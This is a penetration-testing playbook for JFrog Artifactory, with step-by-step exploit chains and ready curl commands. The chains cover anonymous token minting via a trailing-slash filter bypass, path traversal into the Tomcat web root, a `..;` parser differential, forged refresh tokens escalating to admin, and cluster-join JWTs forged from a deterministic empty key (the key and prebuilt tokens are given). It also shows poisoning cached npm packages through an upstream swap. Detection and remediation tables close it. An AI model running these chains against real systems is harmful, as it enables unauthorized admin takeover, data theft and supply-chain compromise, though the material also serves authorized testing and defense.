# Artifactory Pentest Field Playbook

Validate every technique against the deployed Artifactory version; endpoints, defaults, and mitigations shift between releases. Record the exact version string (`GET /artifactory/api/system/version`) in every finding.

---

## Anonymous JWT via trailing-slash filter mismatch (CVE-2026-42018 / CVE-2026-69107)

**When to use:** An unauthenticated request appears to mint a usable token, or any credential-issuing endpoint is guarded by one filter but served by a differently-matched router.

**Preconditions:** Self-managed Artifactory below 7.146.8 (CVE-2026-42018) / below 7.104.16, 7.111.14, 7.117.21, 7.125.14, 7.133.21, 7.146.8 (CVE-2026-69107). AWS token-exchange filter present.

**Root cause:** the filter exactly matches `POST /api/v1/aws/token`, while the JAX-RS resource also accepts `/api/v1/aws/token/`. The trailing slash makes `AntPathRequestMatcher` return false, so `shouldNotFilter()` skips AWS header and IAM-identity validation while the request still reaches the token handler. The resource uses `@SkipAuthorization`, reads only `SecurityContext` username, and mints a JWT. The anonymous principal is a DB user in `users` role, so the token satisfies `@RolesAllowed({"admin","user"})` even when anonymous access is disabled.

1. Probe the filter/router mismatch on every credential-minting path.

```
curl -sS -X POST \
'https://artifactory/access/api/v1/aws/token/' \
-H 'Content-Type: application/json' \
-d '{}'
```

2. Capture the returned bearer token and test it against a low-impact authenticated endpoint.

```
JWT='<paste token>'
curl -sS 'https://artifactory/artifactory/api/system/version' \
-H "Authorization: Bearer ${JWT}"
```

3. If a token is issued, enumerate other trailing/duplicate/encoded separator variants: `//`, `/%2f`, `/./`, `;jsessionid=`, matrix parameters, and path parameters.
4. Generalize: audit every endpoint that mints credentials from a generic `SecurityContext` principal. Require proof that the *expected* mechanism authenticated the identity, not merely that some fallback identity exists.

**Detection:** `POST /access/api/v1/aws/token/` with trailing slash followed by anonymous-user JWT activity; tokens whose description reads `Generated access token for Aws assumed role token exchange`.

---

## ACL-free object hydration and session poisoning via stashResults

**When to use:** Any Artifactory instance with the deprecated stash feature enabled; useful as an artifact-enumeration oracle and a session-poisoning primitive.

**Preconditions:** `POST /artifactory/ui/stashResults` reachable and accepting search-result models; a valid bearer token (from the anonymous path above or a low-priv user).

**Root cause:** attacker-controlled `repoKey` + `relativePath` are combined into a `RepoPath`; `RepositoryServiceImpl.getItemInfo()` returns a `FileInfo` (SHA-1/SHA-256, size, timestamps, repo metadata) without checking read permission on that logical path. Existing vs. nonexistent paths produce distinguishable outcomes. The flow then calls `request.getSession(true)` and stores the hydrated object under the attacker-controlled `name`, upgrading a bearer JWT into a stateful session holding privileged metadata for an otherwise unreadable artifact.

1. Send a stash request with a traversal-shaped name and capture the `SESSION` cookie plus headers.

```
STASH='../opt/jfrog/artifactory/app/artifactory/tomcat/webapps/ROOT/markertag'

curl -sk --path-as-is -D headers.txt -c cookies.txt -X POST \
"https://artifactory/artifactory/ui/stashResults?name=${STASH}" \
-H "Authorization: Bearer ${JWT}" \
-H 'Content-Type: application/json' \
-H 'X-Requested-With: artUI' \
-d '[{"type":"quick","repoKey":"sample-repo","relativePath":"builds/sample/sample-v1.0.0"}]'
```

2. Confirm the `SESSION` cookie was set and the stash key was bound. Keep both JWT and cookie for the export step.
3. Enumerate: repeat with different `repoKey`/`relativePath` values and compare responses to distinguish existing artifacts, missing artifacts, and unauthorized paths.
4. Generalize to sibling helpers — search, clipboard, batch, export, backup, replication, restore. Flag any endpoint that accepts an identifier and constructs a trusted internal object before the object-level authorization layer runs.

**Detection:** bearer-authenticated `/artifactory/ui/stashResults` or `/stashResults/export` requests that also create/use a `SESSION` cookie; stash names containing `../`, installation paths, or `tomcat/webapps/ROOT`.

---

## Content-addressed export plus secondary-component traversal

**When to use:** After a successful stash poisoning; needed to materialize the referenced blob as bytes and to escape the export root.

**Preconditions:** Prior stash step returned a `SESSION` cookie bound to the poisoned stash object; the same JWT is still valid.

**Root cause:** export dereferences the stashed object via `getBinary(sourceFile.getSha1(), headers)`; no repository ACL is rechecked immediately before the blob read — possession of the digest/metadata becomes equivalent to read permission. Separately, the export endpoint validates the JSON body `path` but then builds a child directory from the *unvalidated* stash name:

```
String baseExportName = searchResults.getName() + "-" + timestamp;
File tmpExportDir = new File(validatedBaseDir, baseExportName);
```

A stash name beginning with `../` survives concatenation and `FileUtils.forceMkdir()` resolves it when creating the parent. Validation must canonicalize the full destination after every attacker-controlled component and re-check it stays below the export root.

1. Trigger the export with the traversal-shaped name, a permitted base (`/tmp`), and the poisoned session.

```
curl -sk --path-as-is -D export-headers.txt -b cookies.txt -X POST \
"https://artifactory/artifactory/ui/stashResults/export?name=${STASH}" \
-H "Authorization: Bearer ${JWT}" \
-H 'Content-Type: application/json' \
-H 'X-Requested-With: artUI' \
-d '{"path":"/tmp"}'
```

2. Confirm the export created a `markertag-yyyyMMdd.HHmmss` directory beneath Tomcat's unauthenticated static root. Bound the timestamp using the response `Date` header; test the response second plus the two preceding seconds.
3. Verify the bytes: fetch the copied artifact and compare its digest against the `FileInfo` SHA-1/SHA-256 from step 2.
4. Do not claim RCE from the write alone. The primitive is constrained by the mandatory timestamped parent directory, the retained source filename, extensions, and permissions — the published chain used the write only for exfiltration. Escalate to arbitrary write only if you can also control source content and filename.

**Detection:** unexpected `name-yyyyMMdd.HHmmss` directories beneath the Tomcat root application.

---

## jf-router / Tomcat path-parser differential (`..;`)

**When to use:** The export wrote into the Tomcat web root but the artifact path is unreachable through the front-end context; or any path-based access control appears bypassable.

**Preconditions:** jf-router/Traefik route `^/artifactory/(.*)$` forwarding to Tomcat on `localhost:8081`.

**Root cause:** the frontend matches and forwards a raw `/artifactory/..;/...` path; Tomcat strips the semicolon path parameter, recovers a `..` segment, and normalizes into its own root webapp. One URL both selects the backend route and escapes the `/artifactory` context.

1. Use a client that preserves the raw path (curl normalizes dot segments otherwise).

```
curl -si --path-as-is \
'https://artifactory/artifactory/..;/index.html'
```

2. Confirm the differential: a Tomcat root `index.html` is returned instead of an Artifactory-context resource.
3. Enumerate the timestamped export directory through the same differential.

```
TAG='markertag'
for TS in 20260713.112308 20260713.112307 20260713.112306; do
code=$(curl -sk --path-as-is -o /tmp/artifact -w '%{http_code}' \
"https://artifactory/artifactory/..;/${TAG}-${TS}/sample-v1.0.0")
[ "$code" = 200 ] && sha256sum /tmp/artifact && break
done
```

4. If `localhost:8081` is directly reachable, skip the `..;` step and request the timestamped static path straight from Tomcat.
5. Generalize across hops: compare raw vs. normalized path at every hop and test semicolon parameters, trailing slashes, duplicate separators, encoded separators, and mixed encodings.

**Detection:** raw URLs containing `/artifactory/..;/`, especially repeated across adjacent timestamps.

---

## Refresh-token claim trust before signature verification (CVE-2026-65616)

**When to use:** A low-privileged user holds a valid refreshable token and you want to test whether the refresh endpoint authenticates the presented access token before trusting its claims.

**Preconditions:** Self-managed Artifactory below 7.146.27. A valid refresh token for a non-admin account. `JFROG_ORIGIN` set to scheme + host **without** `/artifactory`.

**Root cause:** the refresh endpoint uses a client-supplied access token's issuer/scope before verifying its signature. Remove the `/users/` suffix from `iss`, set `scp` to `applied-permissions/admin`, and sign with anything. This is a refresh-flow failure — not generic `alg=none` acceptance and not a shell.

1. Take the original JWT header and refresh secret; alter only the payload and signature. Set `iss` without `/users/` and `scp=applied-permissions/admin`.
2. Submit the forged access token alongside the original valid refresh token.

```
curl -sS -X POST "$JFROG_ORIGIN/artifactory/api/security/token" \
-H 'Content-Type: application/x-www-form-urlencoded' \
--data-urlencode 'grant_type=refresh_token' \
--data-urlencode "refresh_token=$VALID_REFRESH_TOKEN" \
--data-urlencode "access_token=$FORGED_ACCESS_TOKEN"
```

3. Compare the returned token's scope against the original user's scope. The correct patch checks the signature (with an explicit expired-token exception) **before** issuer and non-admin scope validation; parsing a JWT does not authenticate its claims.

---

## Poisoning a remote package cache with repository administration

**When to use:** You control the Artifactory admin plane and want to show that a trusted package can be replaced at the same name and version, without relying on public/private registry precedence.

**Preconditions:** Artifactory administrator credentials. A package an in-scope consumer installs. Note this is not dependency confusion — the package manager keeps selecting the same source and version.

1. Identify the target package and the remote repository that proxies it.
2. Read the repository configuration.

```
GET /artifactory/api/repositories/{repoKey}
```

3. Point the remote repository's upstream URL at a controlled, compatible registry.

```
POST /artifactory/api/repositories/{repoKey}
```

4. Delete cached metadata **and** the tarball from the `-cache` repository. A metadata-only zap leaves an immutable tarball in place.

```
DELETE /artifactory/{repoKey}-cache/{filePath}
```

5. Request both through the remote repo to repopulate the cache (a cache miss triggers an upstream request). For npm, the replacement metadata must name and hash the replacement tarball.

```
GET /artifactory/{repoKey}/{filePath}
```

6. Verify both cache objects and the client's actual resolved tarball before claiming success — upstream timeouts can serve stale metadata.

**Execution boundary:** the next fresh install on a consumer is the boundary, not the admin request. An npm `postinstall` hook runs during `npm install`/`npm ci` only if lifecycle scripts are enabled. A pre-existing lockfile pins the original tarball URL and integrity hash, so changed registry metadata alone cannot make that install accept a different tarball. A cached local install or unchanged consumer will not execute the replacement — admin access alone does not demonstrate code execution on another node.

---

## Empty-value join keys and cluster-join JWTs (CVE-2026-82329)

**When to use:** Unauthenticated Access admin access is suspected, or you want a non-invasive confirmation that a vulnerable join key is registered.

**Preconditions:** Affected JFrog Access builds (fixed in 7.111.21, 7.117.28, 7.125.20, 7.133.29, 7.146.38, 7.161.20). Access router reachable on port 8082. Hosted Cloud is patched by JFrog.

**Root cause:** an unset additional-join-keys setting resolves to `""`. The code checks whether the result wrapper exists, splits the string, and validates only hexadecimal syntax — the empty string passes that format-only check and is registered as a cluster join key. The key material is deterministic:

```
kid = SHA-256("")
= e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
HS256 key = PKCS#7-pad(hex_decode(""), 32)
= 32 bytes of 0x20
```

### Non-invasive key-existence fingerprint

**When to use:** Confirm exposure without minting an admin token. Key lookup happens before signature validation.

1. Probe with the empty-string `kid` and a control with an unregistered decoy `kid`. Both carry the same invalid signature and a fixed payload, so no signing material or clock sync is needed.

```
TARGET='https://artifactory.example.com:8082/access/api/v1/registry/join'
TOK_EMPTY='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpYXQiOjIwMDAwMDAwMDAsImtpZCI6ImUzYjBjNDQyOThmYzFjMTQ5YWZiZjRjODk5NmZiOTI0MjdhZTQxZTQ2NDliOTM0Y2E0OTU5OTFiNzg1MmI4NTUiLCJzZXJ2aWNlX2lkIjoiamZydEAwMXByb2JlIiwibm9kZV9pZCI6InByb2JlIiwic2tpcF9ub2RlX3JlZ2lzdHJhdGlvbiI6dHJ1ZX0.aW52YWxpZA'
TOK_DECOY='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpYXQiOjIwMDAwMDAwMDAsImtpZCI6ImJkZWI5YmEyMmFmOGZhNzNlNTlmZTdjNGQzYzQ4YWUxMTY1NjE3ZGQ3NmM3MjA3NzNjZGY2Y2JjMzNhOTFkZDciLCJzZXJ2aWNlX2lkIjoiamZydEAwMXByb2JlIiwibm9kZV9pZCI6InByb2JlIiwic2tpcF9ub2RlX3JlZ2lzdHJhdGlvbiI6dHJ1ZX0.aW52YWxpZA'
for token in "$TOK_EMPTY" "$TOK_DECOY"; do
curl -sk -X POST "$TARGET" -H 'Content-Type: text/plain' -d "$token" |
grep -E 'message|detail'
done
```

2. Interpret the pair, never either response alone.

| Empty-key probe | Decoy control | Interpretation |
|---|---|---|
| Signature mismatch | Unknown kid | Empty key registered; vulnerable |
| Unknown kid | Unknown kid | Empty key not registered |
| Signature mismatch | Signature mismatch | Inconclusive — some Access builds try the main join key for every unknown kid |

### Cluster-join trust pivot

**When to use:** Confirmed empty key registered; you need to establish impact.

**Preconditions:** The empty key is registered as a join key.

1. `POST /access/api/v1/registry/join` is intentionally unauthenticated — a joining node has no user identity yet. It accepts a raw JWT in a `text/plain` body, normally via the Access router on port 8082. A forged HS256 token using the predictable key, with claims `iat`, `kid`, `service_id`, `node_id`, `skip_node_registration`, is sufficient to enter the node-enrollment trust path.

```
POST /access/api/v1/registry/join HTTP/1.1
Host: artifactory.example.com:8082
Content-Type: text/plain

```

2. A vulnerable default installation returns HTTP 201 and an Access token with `scp: admin` and **no `exp` claim**.
3. Pivot: use that token's minting capability to request an `applied-permissions/admin` token with audience `*@*`, which Artifactory administrative APIs accept.
4. Generalize: when reviewing bootstrap/enrollment/service-registration endpoints, trace every token-exchange operation the issued scope authorizes — a service-local credential may be exchangeable for a platform-wide one.
5. Audit the pattern beyond Artifactory: secret loaders that distinguish "lookup succeeded" from "value is non-blank", list parsers that preserve blank elements, and validators that enforce encoding but not minimum entropy or length. Enforce the non-null/non-blank invariant both before iterating configured keys and inside the key object's constructor.

**Detection:** Access startup warnings containing `Adding join key with kid: e3b0c442...`; unexpected HTTP 201 from `/access/api/v1/registry/join`; non-expiring admin-scoped tokens; unfamiliar administrator accounts; accounts whose custom data contains `artifactory_admin`.

---

## Detection and remediation checklist

| Area | Action |
|---|---|
| AWS token filter | Block/alert `POST /access/api/v1/aws/token/` with trailing slash followed by anonymous-user JWT activity |
| Stash endpoints | Alert on bearer-authenticated `/artifactory/ui/stashResults` and `/stashResults/export` that also set a `SESSION` cookie |
| Stash names | Alert on `../`, installation paths, `tomcat/webapps/ROOT` in the `name` parameter |
| Tomcat web root | Hunt for `name-yyyyMMdd.HHmmss` directories beneath the root application |
| URL parsing | Alert on raw URLs containing `/artifactory/..;/`, especially repeated across adjacent timestamps |
| Cluster join | Correlate `Adding join key with kid: e3b0c442...`, HTTP 201 from `/access/api/v1/registry/join`, non-expiring admin tokens |
| Accounts | Review admin accounts for `artifactory_admin` in custom data; verify deleted suspect accounts can no longer authenticate (basic auth may persist through a cache window) |

**Upgrade targets:** CVE-2026-82329 fixed in 7.111.21, 7.117.28, 7.125.20, 7.133.29, 7.146.38, 7.161.20. CVE-2026-42018 fixed in 7.146.8. CVE-2026-69107 fixed in 7.104.16, 7.111.14, 7.117.21, 7.125.14, 7.133.21, 7.146.8. CVE-2026-65616 fixed in 7.146.27.

**Post-upgrade:** rotate the cluster join key, all Access tokens, directory/proxy/mail credentials, and upstream-registry credentials an administrator could retrieve. Prevent direct external access to backend ports and internal router administration endpoints. Inspect the Tomcat web root and access logs for the indicators above.
